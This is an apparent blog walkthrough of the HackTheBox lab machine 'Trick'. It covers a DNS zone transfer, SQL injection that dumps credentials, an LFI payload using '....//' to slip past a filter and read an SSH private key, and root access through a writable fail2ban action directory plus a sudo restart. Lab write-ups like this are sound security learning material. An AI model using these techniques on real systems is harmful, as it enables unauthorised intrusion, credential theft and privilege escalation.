---
title: "Hackthebox Trick Walkthrough"
description: "Hackthebox Trick Walkthrough"
date: 2026-11-02 11:37:01 +0530
categories: [Walkthrough]
tags: [hackthebox,Trick,Walkthrough,Linux]
image :
    path : /assets/img/trick/banner.png
---

- Trick is a Linux Easy Level Machine . a DNS zone transfer reveals hidden vhosts , an SQL injection and an LFI across two of them let me read a user's SSH key , and a writable fail2ban action directory plus a sudo restart gives root .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

- nmap shows ssh , smtp , DNS and http .

```
$ nmap -sC -sV -p- 10.129.227.180 --min-rate=5000 -oN trick.nmap

22/tcp open  ssh     OpenSSH 7.9p1 Debian
25/tcp open  smtp    Postfix
53/tcp open  domain  ISC BIND 9.11.5
80/tcp open  http    nginx 1.14.2
```

- a DNS server is the interesting bit . i guess the domain `trick.htb` and try a zone transfer , which succeeds and leaks a subdomain .

```
$ dig axfr @trick.htb trick.htb
preprod-payroll.trick.htb. CNAME trick.htb.
```

![](/assets/img/trick/20260119093323.png)
![](/assets/img/trick/20260119095447.png)
![](/assets/img/trick/20260119095500.png)

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
-----

- `preprod-payroll.trick.htb` is an "Employee's Payroll Management System" login . the login is injectable , and sqlmap dumps the admin creds .

![](/assets/img/trick/20260119095741.png)
![](/assets/img/trick/20260119100333.png)

```
Enemigosss : SuperGucciRainbowCake
```

- those don't work for SSH . but i can use the SQLi to read files , so i pull the nginx config , which reveals a third vhost `preprod-marketing.trick.htb` .

- that marketing site has a `page` parameter with a weak LFI filter : it strips `../` once , so `....//` survives the replacement . i use it to read michael's private key .

![](/assets/img/trick/20260119101939.png)
![](/assets/img/trick/20260119111422.png)
![](/assets/img/trick/20260119111457.png)

```
http://preprod-marketing.trick.htb/index.php?page=....//....//....//home/michael/.ssh/id_rsa
```

![](/assets/img/trick/20260119111515.png)

- that key logs me in as michael , who has the user flag .

```
$ ssh michael@10.129.227.180 -i id_rsa
michael@trick:~$ cat user.txt
```

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

- `sudo -l` lets michael restart fail2ban .

```
michael@trick:~$ sudo -l
    (root) NOPASSWD: /etc/init.d/fail2ban restart
```

- michael is in the `security` group , which owns `/etc/fail2ban/action.d/` . fail2ban runs its ban/unban actions as root , so i replace the `iptables-multiport.conf` action with one that runs my command , then trigger a restart ( and a few failed SSH logins to fire the ban action ) .

![](/assets/img/trick/20260119120914.png)
![](/assets/img/trick/20260119122335.png)

```
michael@trick:~$ cp iptables-multiport.conf /etc/fail2ban/action.d/
michael@trick:~$ sudo /etc/init.d/fail2ban restart
michael@trick:/tmp$ /tmp/bash -p
bash-5.0# cat /root/root.txt
```

- Trick done . zone transfer for recon , SQLi plus a filter-bypass LFI for the key , and a classic fail2ban action-directory write for root .

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------
I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
